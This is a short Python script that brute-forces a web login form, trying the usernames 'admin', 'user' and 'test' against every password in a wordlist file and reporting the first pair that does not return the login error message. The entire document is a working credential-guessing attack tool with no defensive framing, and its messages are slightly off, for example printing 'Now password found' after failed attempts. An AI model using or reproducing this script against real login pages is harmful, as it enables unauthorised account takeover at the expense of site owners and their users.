from requests import *
import sys 

target = input("input target: ")
usernames = ["admin", 'user', 'test']
password_file = "../top_username.txt"
error_message = "Username or password invalid"

for username in usernames:
    with open(password_file, 'r') as password_list:
        for password in password_list:
            password = password.strip("\n").encode()
            sys.stdout.write(f" Attempting user:password  ---  {username}:{password.decode()}")
            sys.stdout.flush()
            r = post(target, data={"username": username, "password": password })
            if error_message in r.content.decode():
                pass
            else:
                sys.stdout.write('\n')
                sys.stdout.write(f"Valid password {password} was found to user {username}")
                sys.exit()
                   
            sys.stdout.flush()
            sys.stdout.write("\n")
            sys.stdout.write("Now password found")
            sys.stdout.write("\n")
